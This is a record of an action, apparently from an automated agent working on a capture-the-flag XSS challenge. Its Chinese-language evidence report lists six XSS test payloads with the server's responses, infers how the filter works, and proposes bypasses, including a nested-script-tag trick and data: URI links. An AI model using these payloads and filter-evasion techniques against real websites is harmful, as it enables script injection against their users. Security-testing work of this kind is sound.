# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 整理6组基线payload的过滤行为结论并输出证据

## Params

```json
{"@action":"output_evidence","evidence":"## 基线Payload过滤机制确认结果\n\n### 测试矩阵\n\n| # | Payload | 状态码 | 响应体大小 | 反射行为 | 页面状态 |\n|---|---------|--------|-----------|---------|----------|\n| 1 | `\u003cscript\u003ealert('XSS')\u003c/script\u003e` | 200 | 920B | `alert('XSS')` 原样反射，`\u003cscript\u003e`/`\u003c/script\u003e`标签被移除 | Failed |\n| 2 | `\u003cimg src=x onerror=alert('XSS')\u003e` | 200 | 918B | 完全无反射（等同空输入） | Let the game begin |\n| 3 | `\u003csvg/onload=alert('XSS')\u003e` | 200 | 918B | 完全无反射（等同空输入） | Let the game begin |\n| 4 | `javascript:alert('XSS')` | 500 | 290B | 服务端异常崩溃 | - |\n| 5 | `\" onmouseover=\"alert('XSS')\"` | 200 | 936B | 完整原样反射，无任何过滤 | Failed |\n| 6 | `alert('XSS')` | 500 | 290B | 服务端异常崩溃 | - |\n\n### 过滤规则推断\n\n1. **`\u003cscript\u003e` 标签**：服务端执行了精确的 `.replace('\u003cscript\u003e', '').replace('\u003c/script\u003e', '')` 式字符串移除，保留标签间内容。\n2. **`\u003cimg` 和 `\u003csvg` 模式**：触发完全拒绝逻辑（输入被当作空值处理，不进入反射路径）。可能是正则匹配 `onerror`/`onload` 或匹配 `\u003cimg`/`\u003csvg` 后直接丢弃整个输入。\n3. **`javascript:` 协议和裸 `alert()`**：触发 500 错误，说明服务端代码在处理这类输入时抛出未捕获异常（可能是 Python 代码中 eval/exec 相关逻辑崩溃，或正则处理异常）。\n4. **无尖括号的事件属性字符串**（如 `\" onmouseover=\"`）：完全透传，无任何过滤或编码。当前注入上下文为普通文本节点，`\"` 和 `onmouseover=` 在此上下文中不会被浏览器解析为属性，不会执行。\n\n### 关键绕过线索\n\n- **嵌套标签绕过（针对 script 剥离）**：`\u003csc\u003cscript\u003eript\u003ealert('XSS')\u003c/sc\u003c/script\u003eipt\u003e` → 如果 `.replace()` 为单遍执行，移除内层 `\u003cscript\u003e`/`\u003c/script\u003e` 后拼接出完整的 `\u003cscript\u003ealert('XSS')\u003c/script\u003e`。\n- **绕过 `\u003cimg`/`\u003csvg` 黑名单**：需寻找既不含这些字符串前缀又能触发 JS 执行的标签。候选：`\u003ca href=\"data:text/html,...\"\u003e` 等（但需验证 `data` 是否也被过滤）。\n- **500 错误分析**：`alert()` 和 `javascript:` 触发崩溃可能与服务端验证逻辑中的 regex 或模板渲染异常相关，后续可尝试变形（如 `aleRt`、`alert\\u0028`）观察是否绕过。","human_readable_thought":"整理6组基线payload的过滤行为结论并输出证据","identifier":"baseline_filter_results","next_movements":[{"content":"6组基线payload过滤行为已确认，输出证据","id":"baseline_filter_done","op":"add"}]}
```

